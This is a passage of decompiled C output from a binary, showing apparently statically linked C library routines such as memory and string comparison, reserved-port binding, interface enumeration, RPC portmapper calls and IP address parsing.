  }
  uVar4 = 0xffffffff;
  uVar3 = *param_1 | 8;
LAB_0041d4ac:
  *param_1 = uVar3;
  return uVar4;
}

// ---- FUN_0041d4d0 @ 0041d4d0 ----

undefined4 FUN_0041d4d0(int param_1,longlong *param_2,undefined4 param_3)

{
  undefined4 uVar1;
  longlong lVar2;
  
  lVar2 = (*(code *)PTR_FUN_00468bbc)
                    (*(undefined4 *)(param_1 + 4),param_2,*(undefined4 *)param_2,(int)*param_2,
                     param_3);
  uVar1 = (undefined4)lVar2;
  if (-1 < lVar2) {
    *param_2 = lVar2;
    uVar1 = 0;
  }
  return uVar1;
}

// ---- FUN_0041d540 @ 0041d540 ----

undefined4 FUN_0041d540(ushort *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined1 auStack_28 [16];
  
  iVar3 = *(int *)(param_1 + 0x1a);
  if (iVar3 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,param_1 + 0x1c);
    (*(code *)PTR_FUN_0046934c)(param_1 + 0x1c);
  }
  if ((*param_1 & 0xc0) != 0xc0) {
    uVar2 = 0xffffffff;
    iVar1 = (*(code *)PTR_FUN_00468db0)(param_1,0x80);
    if (iVar1 != 0) goto LAB_0041d604;
  }
  uVar2 = (*(code *)PTR_FUN_00469030)(param_1,param_2,param_3);
LAB_0041d604:
  if (iVar3 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_28,1);
  }
  return uVar2;
}

// ---- FUN_0041d650 @ 0041d650 ----

undefined4 FUN_0041d650(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  int iVar2;
  undefined1 auStack_28 [16];
  
  iVar2 = *(int *)(param_2 + 0x34);
  if (iVar2 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,param_2 + 0x38);
    (*(code *)PTR_FUN_0046934c)(param_2 + 0x38);
  }
  uVar1 = (*(code *)PTR_FUN_004692a0)(param_1,param_2);
  if (iVar2 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_28,1);
  }
  return uVar1;
}

// ---- FUN_0041d720 @ 0041d720 ----

int FUN_0041d720(uint *param_1,uint *param_2,uint param_3)

{
  byte bVar1;
  byte bVar2;
  bool bVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint *puVar7;
  uint *puVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  
  uVar4 = (uint)param_2 & 3;
  if (param_3 < 0x10) goto LAB_0041d9cc;
  while (uVar4 != 0) {
    bVar2 = *(byte *)param_1;
    bVar1 = *(byte *)param_2;
    param_1 = (uint *)((int)param_1 + 1);
    param_2 = (uint *)((int)param_2 + 1);
    if ((uint)bVar2 - (uint)bVar1 != 0) {
      return (uint)bVar2 - (uint)bVar1;
    }
    param_3 = param_3 - 1;
    uVar4 = (uint)param_2 & 3;
  }
  uVar4 = (uint)param_1 & 3;
  uVar13 = param_3 >> 2;
  if (uVar4 == 0) {
    uVar4 = uVar13 & 3;
    if (uVar4 == 1) {
      uVar12 = *param_1;
      uVar4 = *param_2;
      uVar13 = uVar13 - 1;
      puVar7 = param_1 + 1;
      puVar8 = param_2 + 1;
      goto LAB_0041d7e0;
    }
    if (uVar4 == 0) {
      uVar11 = *param_1;
      uVar9 = *param_2;
      puVar7 = param_1;
      puVar8 = param_2;
      goto LAB_0041d7f0;
    }
    uVar11 = *param_1;
    uVar9 = *param_2;
    if (uVar4 == 3) {
      puVar7 = param_1 + -1;
      puVar8 = param_2 + -1;
      uVar13 = uVar13 + 1;
      uVar4 = uVar9;
      uVar12 = uVar11;
      goto LAB_0041d800;
    }
    puVar7 = param_1 + -2;
    puVar8 = param_2 + -2;
    uVar13 = uVar13 + 2;
    do {
      uVar12 = puVar7[3];
      uVar4 = puVar8[3];
      bVar3 = uVar9 < uVar11;
      if (uVar11 != uVar9) goto LAB_0041d980;
      uVar13 = uVar13 - 4;
      puVar7 = puVar7 + 4;
      if (uVar13 == 0) {
        if (uVar12 == uVar4) goto LAB_0041d974;
        break;
      }
      puVar8 = puVar8 + 4;
LAB_0041d7e0:
      uVar11 = *puVar7;
      uVar9 = *puVar8;
      if (uVar12 != uVar4) break;
LAB_0041d7f0:
      bVar3 = uVar9 < uVar11;
      uVar4 = puVar8[1];
      uVar12 = puVar7[1];
      if (uVar11 != uVar9) goto LAB_0041d980;
LAB_0041d800:
      uVar11 = puVar7[2];
      uVar9 = puVar8[2];
    } while (uVar12 == uVar4);
    bVar3 = uVar4 < uVar12;
  }
  else {
    iVar5 = uVar4 * 8;
    puVar7 = (uint *)((uint)param_1 & 0xfffffffc);
    uVar12 = uVar4 * -8 + 0x20;
    uVar4 = uVar13 & 3;
    if (uVar4 == 1) {
      uVar13 = uVar13 - 1;
      uVar11 = puVar7[1];
      uVar9 = *puVar7;
      uVar4 = *param_2;
      puVar7 = puVar7 + 2;
      puVar8 = param_2 + 1;
      uVar9 = uVar9 << iVar5;
      goto LAB_0041d8e0;
    }
    if (uVar4 == 0) {
      uVar11 = *puVar7;
      uVar6 = puVar7[1];
      uVar10 = *param_2;
      puVar7 = puVar7 + 1;
      puVar8 = param_2;
      goto LAB_0041d8f8;
    }
    uVar10 = *param_2;
    uVar6 = *puVar7;
    uVar9 = puVar7[1];
    if (uVar4 == 3) {
      puVar8 = param_2 + -1;
      uVar13 = uVar13 + 1;
      uVar4 = uVar10;
      uVar11 = uVar9;
      goto LAB_0041d914;
    }
    puVar7 = puVar7 + -1;
    puVar8 = param_2 + -2;
    uVar13 = uVar13 + 2;
    uVar11 = uVar6;
    do {
      uVar6 = uVar11 << iVar5 | uVar9 >> (uVar12 & 0x1f);
      uVar11 = puVar7[3];
      uVar4 = puVar8[3];
      bVar3 = uVar10 < uVar6;
      if (uVar6 != uVar10) break;
      uVar13 = uVar13 - 4;
      uVar9 = uVar9 << iVar5;
      if (uVar13 == 0) {
        uVar9 = uVar9 | uVar11 >> (uVar12 & 0x1f);
        if (uVar9 == uVar4) goto LAB_0041d974;
        bVar3 = uVar4 < uVar9;
        break;
      }
      puVar7 = puVar7 + 4;
      puVar8 = puVar8 + 4;
LAB_0041d8e0:
      uVar9 = uVar9 | uVar11 >> (uVar12 & 0x1f);
      uVar6 = *puVar7;
      uVar10 = *puVar8;
      bVar3 = uVar4 < uVar9;
      if (uVar9 != uVar4) break;
LAB_0041d8f8:
      uVar9 = uVar11 << iVar5 | uVar6 >> (uVar12 & 0x1f);
      bVar3 = uVar10 < uVar9;
      uVar4 = puVar8[1];
      uVar11 = puVar7[1];
      if (uVar9 != uVar10) break;
LAB_0041d914:
      uVar6 = uVar6 << iVar5 | uVar11 >> (uVar12 & 0x1f);
      uVar9 = puVar7[2];
      uVar10 = puVar8[2];
      bVar3 = uVar4 < uVar6;
    } while (uVar6 == uVar4);
  }
LAB_0041d980:
  iVar5 = -1;
  if (bVar3) {
    iVar5 = 1;
  }
  goto LAB_0041d98c;
LAB_0041d974:
  iVar5 = 0;
LAB_0041d98c:
  if (iVar5 != 0) {
    return iVar5;
  }
  param_2 = (uint *)((int)param_2 + (param_3 & 0xfffffffc));
  param_1 = (uint *)((int)param_1 + (param_3 & 0xfffffffc));
  param_3 = param_3 & 3;
LAB_0041d9cc:
  while( true ) {
    if (param_3 == 0) {
      return 0;
    }
    bVar2 = *(byte *)param_1;
    param_1 = (uint *)((int)param_1 + 1);
    if ((uint)bVar2 - (uint)*(byte *)param_2 != 0) break;
    param_2 = (uint *)((int)param_2 + 1);
    param_3 = param_3 - 1;
  }
  return (uint)bVar2 - (uint)*(byte *)param_2;
}

// ---- FUN_0041d9e0 @ 0041d9e0 ----

uint * FUN_0041d9e0(uint *param_1,uint param_2)

{
  uint uVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  uint *puVar5;
  
  param_2 = param_2 & 0xff;
  while (puVar4 = param_1, ((uint)puVar4 & 3) != 0) {
    param_1 = (uint *)((int)puVar4 + 1);
    if (*(byte *)puVar4 == param_2) {
      return puVar4;
    }
  }
  uVar1 = param_2 | param_2 << 8;
  while( true ) {
    do {
      puVar5 = puVar4;
      uVar2 = (uVar1 | uVar1 << 0x10) ^ *puVar5;
      puVar4 = puVar5 + 1;
    } while (((uVar2 + 0x7efefeff ^ ~uVar2) & 0x81010100) == 0);
    if (*(byte *)puVar5 == param_2) break;
    puVar3 = (uint *)((int)puVar5 + 1);
    if (((*(byte *)((int)puVar5 + 1) == param_2) ||
        (puVar3 = (uint *)((int)puVar5 + 2), *(byte *)((int)puVar5 + 2) == param_2)) ||
       (puVar3 = (uint *)((int)puVar5 + 3), (byte)*puVar5 == param_2)) {
      return puVar3;
    }
  }
  return puVar5;
}

// ---- FUN_0041dab0 @ 0041dab0 ----

char * FUN_0041dab0(char *param_1,char *param_2,uint param_3)

{
  char *pcVar1;
  char cVar2;
  char *pcVar3;
  uint uVar4;
  
  pcVar1 = param_1;
  do {
    pcVar3 = pcVar1;
    pcVar1 = pcVar3 + 1;
  } while (*pcVar3 != '\0');
  pcVar3 = pcVar3 + -1;
  if (param_3 < 4) {
    cVar2 = '\0';
  }
  else {
    uVar4 = param_3 >> 2;
    do {
      cVar2 = *param_2;
      uVar4 = uVar4 - 1;
      pcVar3[1] = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
      cVar2 = param_2[1];
      pcVar3[2] = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
      cVar2 = param_2[2];
      pcVar3[3] = cVar2;
      pcVar3 = pcVar3 + 4;
      if (cVar2 == '\0') {
        return param_1;
      }
      cVar2 = param_2[3];
      param_2 = param_2 + 4;
      *pcVar3 = cVar2;
      if (cVar2 == '\0') {
        return param_1;
      }
    } while (uVar4 != 0);
    param_3 = param_3 & 3;
  }
  while( true ) {
    if (param_3 == 0) {
      if (cVar2 != '\0') {
        pcVar3[1] = '\0';
      }
      return param_1;
    }
    cVar2 = *param_2;
    pcVar3 = pcVar3 + 1;
    *pcVar3 = cVar2;
    if (cVar2 == '\0') break;
    param_2 = param_2 + 1;
    param_3 = param_3 - 1;
  }
  return param_1;
}

// ---- FUN_0041db70 @ 0041db70 ----

int FUN_0041db70(char *param_1,char *param_2)

{
  char cVar1;
  char cVar2;
  int iVar3;
  char *pcVar4;
  
  iVar3 = 0;
  while( true ) {
    cVar2 = *param_1;
    pcVar4 = param_2;
    if (cVar2 == '\0') {
      return iVar3;
    }
    do {
      cVar1 = *pcVar4;
      pcVar4 = pcVar4 + 1;
      if (cVar1 == '\0') {
        return iVar3;
      }
    } while (cVar2 != cVar1);
    param_1 = param_1 + 1;
    if (cVar2 == '\0') break;
    iVar3 = iVar3 + 1;
  }
  return iVar3;
}

// ---- FUN_0041dbc0 @ 0041dbc0 ----

int FUN_0041dbc0(uint param_1)

{
  int iVar1;
  
  iVar1 = 1;
  if ((param_1 & 0xffff) == 0) {
    param_1 = (int)param_1 >> 0x10;
    iVar1 = 0x11;
  }
  if ((param_1 & 0xff) == 0) {
    iVar1 = (iVar1 + 8) * 0x1000000 >> 0x18;
    param_1 = (int)param_1 >> 8;
  }
  if ((param_1 & 0xf) == 0) {
    iVar1 = (iVar1 + 4) * 0x1000000 >> 0x18;
    param_1 = (int)param_1 >> 4;
  }
  if ((param_1 & 3) == 0) {
    iVar1 = (iVar1 + 2) * 0x1000000 >> 0x18;
    param_1 = (int)param_1 >> 2;
  }
  if (param_1 == 0) {
    return 0;
  }
  return iVar1 + (param_1 + 1 & 1);
}

// ---- FUN_0041dc50 @ 0041dc50 ----

int FUN_0041dc50(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468d40)();
  iVar2 = (*(code *)PTR_FUN_00469260)(iVar1 + 1);
  if (iVar2 != 0) {
    (*(code *)PTR_FUN_00469090)(iVar2,param_1,iVar1 + 1);
  }
  return iVar2;
}

// ---- FUN_0041dd00 @ 0041dd00 ----

undefined4 FUN_0041dd00(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468bb8)();
  iVar1 = *(int *)(iVar1 + 0x98);
  if (iVar1 != 0) {
    uVar2 = (**(code **)(*(int *)(param_2 + 4) + 0xc))
                      (param_2,iVar1 + 0x28,*(undefined4 *)(iVar1 + 0x3c));
    return uVar2;
  }
  return 0;
}

// ---- FUN_0041dd70 @ 0041dd70 ----

undefined4 * FUN_0041dd70(void)

{
  undefined *puVar1;
  int iVar2;
  undefined *puVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  undefined4 *puVar7;
  undefined1 auStack_28 [4];
  int local_24;
  
  iVar2 = (*(code *)PTR_FUN_00468bb8)();
  puVar7 = *(undefined4 **)(iVar2 + 0x98);
  if (puVar7 == (undefined4 *)0x0) {
    puVar7 = (undefined4 *)(*(code *)PTR_FUN_00469168)(1,0x40);
    if (puVar7 == (undefined4 *)0x0) {
      return (undefined4 *)0x0;
    }
    *(undefined4 **)(iVar2 + 0x98) = puVar7;
  }
  puVar1 = PTR_FUN_004693a0;
  if (puVar7[0xf] == 0) {
    uVar6 = *(undefined4 *)(PTR_DAT_00468e28 + 8);
    uVar4 = *(undefined4 *)PTR_DAT_00468e28;
    uVar5 = *(undefined4 *)(PTR_DAT_00468e28 + 4);
    puVar3 = PTR_00468b4c + 0x40d4;
    *puVar7 = uVar4;
    puVar7[1] = uVar5;
    puVar7[2] = uVar6;
    puVar7[3] = uVar4;
    puVar7[4] = uVar5;
    puVar7[5] = uVar6;
    puVar7[8] = puVar3;
    (*(code *)puVar1)(auStack_28,puVar7 + 10,0x14,0);
    (*(code *)PTR_FUN_004690bc)(auStack_28,puVar7);
    (*(code *)PTR_FUN_004690bc)(auStack_28,puVar7 + 3);
    uVar4 = (**(code **)(local_24 + 0x10))(auStack_28);
    puVar7[0xf] = uVar4;
    if (*(code **)(local_24 + 0x1c) != (code *)0x0) {
      (**(code **)(local_24 + 0x1c))(auStack_28);
    }
  }
  return puVar7;
}

// ---- FUN_0041dec0 @ 0041dec0 ----

bool FUN_0041dec0(undefined4 param_1,int param_2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_00468e70)();
  if (iVar1 != 0) {
    iVar1 = (*(code *)PTR_FUN_00468c30)(param_1,param_2 + 4,0xff);
    if (iVar1 != 0) {
      iVar1 = (*(code *)PTR_thunk_FUN_0041a074_00468c2c)(param_1,param_2 + 8);
      if (iVar1 != 0) {
        iVar1 = (*(code *)PTR_thunk_FUN_0041a074_00468c2c)(param_1,param_2 + 0xc);
        if (iVar1 != 0) {
          iVar1 = (*(code *)PTR_FUN_00468f18)
                            (param_1,param_2 + 0x14,param_2 + 0x10,0x10,4,
                             PTR_thunk_FUN_0041a074_00468c2c);
          return iVar1 != 0;
        }
      }
    }
  }
  return false;
}

// ---- FUN_0041dfa0 @ 0041dfa0 ----

int FUN_0041dfa0(undefined4 param_1,short *param_2)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 *puVar4;
  int iVar5;
  int *piVar6;
  int iVar7;
  short local_28 [8];
  
  if (param_2 == (short *)0x0) {
    param_2 = local_28;
    (*(code *)PTR_FUN_00469208)(param_2,0,0x10);
    local_28[0] = 2;
  }
  else if (*param_2 != 2) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar4 = 0x7b;
    return -1;
  }
  puVar2 = PTR_00468b48;
  if (*(short *)(PTR_00468b48 + -0x2340) == 0) {
    iVar5 = (*(code *)PTR_FUN_00468c60)();
    *(short *)(puVar2 + -0x2340) = (short)iVar5 + (short)(iVar5 / 0x1a8) * -0x1a8 + 600;
  }
  iVar7 = 0;
  piVar6 = (int *)(*(code *)PTR_FUN_00468e48)();
  iVar5 = -1;
  *piVar6 = 0x7d;
  while (((puVar3 = PTR_FUN_00468e0c, puVar2 = PTR_00468b48, bVar1 = iVar7 < 0x1a8,
          iVar7 = iVar7 + 1, bVar1 && (iVar5 < 0)) && (*piVar6 == 0x7d))) {
    iVar5 = (*(short *)(PTR_00468b48 + -0x2340) + 1) * 0x10000;
    param_2[1] = *(short *)(PTR_00468b48 + -0x2340);
    *(short *)(PTR_00468b48 + -0x2340) = (short)((uint)iVar5 >> 0x10);
    if (0x3ff < iVar5 >> 0x10) {
      *(undefined2 *)(puVar2 + -0x2340) = 600;
    }
    iVar5 = (*(code *)puVar3)(param_1,param_2,0x10);
  }
  return iVar5;
}

// ---- FUN_0041e160 @ 0041e160 ----

undefined4 FUN_0041e160(undefined4 *param_1)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  undefined *puVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  undefined4 *puVar10;
  int local_1040;
  undefined4 *local_103c;
  undefined4 local_1038;
  undefined4 local_1034;
  undefined4 local_1030;
  undefined4 local_102c;
  uint local_1028;
  undefined4 local_1024;
  undefined4 local_1020;
  undefined4 local_101c;
  undefined4 auStack_1018 [1024];
  
  iVar3 = (*(code *)PTR_FUN_00468bd4)(2,1,0);
  if (iVar3 < 0) {
    puVar7 = PTR_LAB_00468b50 + 0x2cd0;
  }
  else {
    local_1040 = 0x1000;
    local_103c = auStack_1018;
    iVar4 = (*(code *)PTR_FUN_004690b4)(iVar3,0x8912,&local_1040);
    if (-1 < iVar4) goto LAB_0041e21c;
    puVar7 = PTR_LAB_00468b50 + 0x2ce8;
  }
  do {
    (*(code *)PTR_FUN_00468e20)(puVar7);
    (*(code *)PTR_FUN_00468bb4)(1);
LAB_0041e21c:
    puVar10 = local_103c;
    iVar4 = local_1040;
    bVar1 = true;
    while( true ) {
      while (iVar4 == 0) {
        bVar2 = !bVar1;
        puVar10 = local_103c;
        iVar4 = local_1040;
        bVar1 = false;
        if (bVar2) {
          (*(code *)PTR_FUN_00468b68)(iVar3);
          return 0;
        }
      }
      local_1030 = puVar10[2];
      local_102c = puVar10[3];
      local_1028 = puVar10[4];
      local_1038 = *puVar10;
      local_1034 = puVar10[1];
      local_1024 = puVar10[5];
      local_1020 = puVar10[6];
      local_101c = puVar10[7];
      iVar5 = (*(code *)PTR_FUN_004690b4)(iVar3,0x8913,&local_1038);
      puVar7 = PTR_FUN_00468b68;
      if (iVar5 < 0) break;
      if ((((local_1028 & 0x10000) != 0) && (*(short *)(puVar10 + 4) == 2)) &&
         (((local_1028 & 0x80000) != 0 || (!bVar1)))) {
        uVar8 = puVar10[6];
        uVar9 = puVar10[7];
        uVar6 = puVar10[5];
        *param_1 = puVar10[4];
        param_1[2] = uVar8;
        *(undefined2 *)((int)param_1 + 2) = 0x6f;
        param_1[1] = uVar6;
        param_1[3] = uVar9;
        (*(code *)puVar7)(iVar3);
        return 1;
      }
      puVar10 = puVar10 + 8;
      iVar4 = iVar4 + -0x20;
    }
    puVar7 = PTR_LAB_00468b50 + 0x2d20;
  } while( true );
}

// ---- FUN_0041e368 @ 0041e368 ----

undefined4 FUN_0041e368(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 local_38;
  undefined4 local_34;
  undefined1 auStack_30 [16];
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  local_38 = 0xffffffff;
  iVar1 = (*(code *)(PTR_LAB_00468b50 + -0x1ea0))(auStack_30);
  if (iVar1 != 0) {
    iVar1 = (*(code *)PTR_FUN_00468bdc)
                      (auStack_30,100000,2,*(undefined4 *)(PTR_LAB_00468b50 + 0x2d50),
                       *(undefined4 *)(PTR_LAB_00468b50 + 0x2d54),&local_38,400,400);
    if (iVar1 != 0) {
      local_18 = 0;
      local_14 = 0;
      local_20 = param_1;
      local_1c = param_2;
      (*(code *)**(undefined4 **)(iVar1 + 4))
                (iVar1,2,PTR_FUN_004692fc,&local_20,PTR_FUN_00468c64,&local_34,
                 *(undefined4 *)(PTR_LAB_00468b50 + 0x2d58),
                 *(undefined4 *)(PTR_LAB_00468b50 + 0x2d5c));
      (**(code **)(*(int *)(iVar1 + 4) + 0x10))(iVar1);
      return local_34;
    }
  }
  return 0;
}

// ---- FUN_0041e4a4 @ 0041e4a4 ----

undefined4 FUN_0041e4a4(undefined4 param_1,undefined4 param_2,undefined4 param_3,uint param_4)

{
  int iVar1;
  int iVar2;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 auStack_38 [16];
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  uint local_1c;
  
  local_40 = 0xffffffff;
  iVar1 = (*(code *)(PTR_LAB_00468b50 + -0x1ea0))(auStack_38);
  if (iVar1 != 0) {
    iVar1 = (*(code *)PTR_FUN_00468bdc)
                      (auStack_38,100000,2,*(undefined4 *)(PTR_LAB_00468b50 + 0x2d50),
                       *(undefined4 *)(PTR_LAB_00468b50 + 0x2d54),&local_40,400,400);
    if (iVar1 != 0) {
      local_28 = param_1;
      local_24 = param_2;
      local_20 = param_3;
      local_1c = param_4 & 0xffff;
      iVar2 = (*(code *)**(undefined4 **)(iVar1 + 4))
                        (iVar1,1,PTR_FUN_004692fc,&local_28,PTR_FUN_00468c64,&local_3c,
                         *(undefined4 *)(PTR_LAB_00468b50 + 0x2d58),
                         *(undefined4 *)(PTR_LAB_00468b50 + 0x2d5c));
      if (iVar2 != 0) {
        (*(code *)PTR_FUN_004691ec)(iVar1,PTR_LAB_00468b50 + 0x2d38);
        local_3c = 0;
      }
      (**(code **)(*(int *)(iVar1 + 4) + 0x10))(iVar1);
      return local_3c;
    }
  }
  return 0;
}

// ---- FUN_0041e620 @ 0041e620 ----

int FUN_0041e620(void)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  
  puVar1 = PTR_00468b48;
  iVar2 = *(int *)(PTR_00468b48 + -0x2330);
  if (iVar2 == 0) {
    uVar3 = (*(code *)PTR_FUN_00468e84)();
    *(undefined4 *)(puVar1 + -0x2330) = uVar3;
    iVar2 = *(int *)(puVar1 + -0x2330);
  }
  return iVar2;
}

// ---- FUN_0041e680 @ 0041e680 ----

undefined4 FUN_0041e680(undefined4 param_1,int param_2,uint param_3,int param_4,code *param_5)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  
  uVar3 = 0;
  do {
    bVar1 = param_3 <= uVar3;
    uVar3 = uVar3 + 1;
    if (bVar1) {
      return 1;
    }
    iVar2 = (*param_5)(param_1,param_2,0xffffffff);
    param_2 = param_2 + param_4;
  } while (iVar2 != 0);
  return 0;
}

// ---- FUN_0041e714 @ 0041e714 ----

int FUN_0041e714(int *param_1,int *param_2,uint *param_3,uint param_4,uint param_5,code *param_6)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  
  iVar3 = *param_2;
  iVar2 = (*(code *)PTR_thunk_FUN_0041a074_00468c2c)(param_1,param_3);
  if (iVar2 == 0) {
    return 0;
  }
  uVar5 = *param_3;
  if (uVar5 <= param_4) {
    if (param_5 == 0) {
      trap(0x1c00);
    }
    if (uVar5 <= 0xffffffff / param_5) goto LAB_0041e7b8;
  }
  if (*param_1 != 2) {
    return 0;
  }
LAB_0041e7b8:
  if (iVar3 == 0) {
    if (*param_1 == 1) {
      if (uVar5 == 0) {
        return 1;
      }
      iVar3 = (*(code *)PTR_FUN_00469260)(uVar5 * param_5);
      *param_2 = iVar3;
      if (iVar3 == 0) {
        (*(code *)PTR_FUN_004691a8)(PTR_LAB_00468b50 + 0x2d60,*(undefined4 *)PTR_PTR_00468ef4);
        return 0;
      }
      (*(code *)PTR_FUN_00469208)(iVar3,0,uVar5 * param_5);
    }
    else if (*param_1 == 2) {
      return 1;
    }
  }
  uVar4 = 0;
  iVar2 = 1;
  while( true ) {
    bVar1 = uVar5 <= uVar4;
    uVar4 = uVar4 + 1;
    if ((bVar1) || (iVar2 == 0)) break;
    iVar2 = (*param_6)(param_1,iVar3,0xffffffff);
    iVar3 = iVar3 + param_5;
  }
  if (*param_1 == 2) {
    (*(code *)PTR_FUN_00468d34)(*param_2);
    *param_2 = 0;
  }
  return iVar2;
}

// ---- FUN_0041e8f0 @ 0041e8f0 ----

undefined4 FUN_0041e8f0(char *param_1,undefined4 param_2)

{
  bool bVar1;
  uint uVar2;
  int iVar3;
  byte *pbVar4;
  int iVar5;
  byte local_10 [8];
  
  pbVar4 = local_10;
  bVar1 = false;
  iVar5 = 0;
  local_10[0] = 0;
  while( true ) {
    while( true ) {
      iVar3 = (int)*param_1;
      param_1 = param_1 + 1;
      if (iVar3 == 0) {
        if (iVar5 < 4) {
          return 0;
        }
        (*(code *)PTR_FUN_00469090)(param_2,local_10,4);
        return 1;
      }
      if (9 < iVar3 - 0x30U) break;
      uVar2 = ((uint)*pbVar4 * 10 + iVar3) - 0x30;
      if (0xff < uVar2) {
        return 0;
      }
      *pbVar4 = (byte)uVar2;
      if (!bVar1) {
        iVar5 = iVar5 + 1;
        bVar1 = true;
        if (4 < iVar5) {
          return 0;
        }
      }
    }
    pbVar4 = pbVar4 + 1;
    if (iVar3 != 0x2e) {
      return 0;
    }
    if (!bVar1) {
      return 0;
    }
    bVar1 = false;
    if (iVar5 == 4) break;
    *pbVar4 = 0;
  }
  return 0;
}

// ---- FUN_0041e9e0 @ 0041e9e0 ----

undefined4 FUN_0041e9e0(int param_1,char *param_2,undefined4 param_3)

{
  bool bVar1;
  bool bVar2;
  undefined *puVar3;
  undefined4 uVar4;
  undefined1 *puVar5;
  int iVar6;
  int iVar7;
  undefined1 uVar10;
  int iVar8;
  undefined4 *puVar9;
  undefined1 *puVar11;
  uint uVar12;
  undefined1 *puVar13;
  char *pcVar14;
  undefined1 *puVar15;
  undefined1 auStack_38 [16];
  
  if (param_1 == 2) {
    uVar4 = (*(code *)(PTR_LAB_00468b50 + -0x1710))(param_2,param_3);
    return uVar4;
  }
  if (param_1 != 10) {
    puVar9 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar9 = 0x7c;
    return 0xffffffff;
  }
  puVar5 = (undefined1 *)(*(code *)PTR_FUN_00469208)(auStack_38,0,0x10);
  puVar13 = puVar5 + 0x10;
  if ((*param_2 == ':') && (param_2 = param_2 + 1, *param_2 != ':')) {
    return 0;
  }
  puVar15 = (undefined1 *)0x0;
  do {
    bVar2 = false;
    uVar12 = 0;
    pcVar14 = param_2;
LAB_0041eb9c:
    iVar7 = (*(code *)PTR_FUN_00469380)((int)*param_2);
    puVar3 = PTR_LAB_00468b50;
    uVar10 = (undefined1)(uVar12 >> 8);
    if (iVar7 == 0) {
      puVar11 = puVar5;
      if (bVar2) {
        if (puVar13 < puVar5 + 2) {
          return 0;
        }
        puVar5[1] = (char)uVar12;
        *puVar5 = uVar10;
        puVar11 = puVar5 + 2;
      }
LAB_0041ebd8:
      puVar5 = puVar11;
      if (puVar15 != (undefined1 *)0x0) {
        if (puVar11 == puVar13) {
          return 0;
        }
        iVar7 = 1;
        while( true ) {
          iVar8 = ((int)puVar11 - (int)puVar15) - iVar7;
          bVar2 = (int)puVar11 - (int)puVar15 < iVar7;
          iVar6 = -iVar7;
          iVar7 = iVar7 + 1;
          puVar5 = puVar13;
          if (bVar2) break;
          puVar13[iVar6] = puVar15[iVar8];
          puVar15[iVar8] = 0;
        }
      }
      if (puVar5 != puVar13) {
        return 0;
      }
      (*(code *)PTR_FUN_00469090)(param_3,auStack_38,0x10);
      return 1;
    }
    iVar6 = (*(code *)PTR_FUN_00468b70)(PTR_LAB_00468b50 + 0x2d94,iVar7);
    param_2 = param_2 + 1;
    if (iVar6 != 0) {
      uVar12 = uVar12 << 4 | iVar6 - (int)(puVar3 + 0x2d94);
      bVar2 = true;
      if (0xffff < uVar12) {
        return 0;
      }
      goto LAB_0041eb9c;
    }
    if (iVar7 != 0x3a) {
      if (iVar7 != 0x2e) {
        return 0;
      }
      puVar11 = puVar5 + 4;
      if (puVar13 < puVar11) {
        return 0;
      }
      iVar7 = (*(code *)(PTR_LAB_00468b50 + -0x1710))(pcVar14,puVar5);
      if (iVar7 < 1) {
        return 0;
      }
      goto LAB_0041ebd8;
    }
    if (!bVar2) {
      bVar1 = puVar15 != (undefined1 *)0x0;
      pcVar14 = param_2;
      puVar15 = puVar5;
      if (bVar1) {
        return 0;
      }
      goto LAB_0041eb9c;
    }
    if ((*param_2 == '\0') || (puVar13 < puVar5 + 2)) {
      return 0;
    }
    puVar5[1] = (char)uVar12;
    *puVar5 = uVar10;
    puVar5 = puVar5 + 2;
  } while( true );
}

// ---- FUN_0041ec9c @ 0041ec9c ----

undefined4 FUN_0041ec9c(int param_1,undefined4 param_2,uint param_3)

{
  byte bVar1;
  int iVar2;
  uint uVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 uVar6;
  undefined1 *puVar7;
  int iVar8;
  int iVar9;
  char cStack_31;
  undefined2 local_30;
  undefined1 local_2e [22];
  
  local_30 = *(undefined2 *)(PTR_LAB_00468b50 + 0x2d80);
  (*(code *)PTR_FUN_00468fc8)(local_2e,0,0xf);
  iVar9 = 0;
  iVar8 = 0;
  while( true ) {
    puVar7 = (undefined1 *)((int)&local_30 + iVar8);
    if (3 < iVar9) break;
    uVar3 = (uint)*(byte *)(param_1 + iVar9);
    iVar2 = uVar3 / 100 + 0x30;
    *puVar7 = (char)iVar2;
    if (iVar2 * 0x1000000 >> 0x18 == 0x30) {
      iVar5 = (uVar3 / 10) % 10 + 0x30;
      *puVar7 = (char)iVar5;
      iVar2 = iVar8;
      if (iVar5 * 0x1000000 >> 0x18 != 0x30) {
        iVar2 = iVar8 + 1;
      }
    }
    else {
      iVar2 = iVar8 + 2;
      *(char *)((int)&local_30 + iVar8 + 1) =
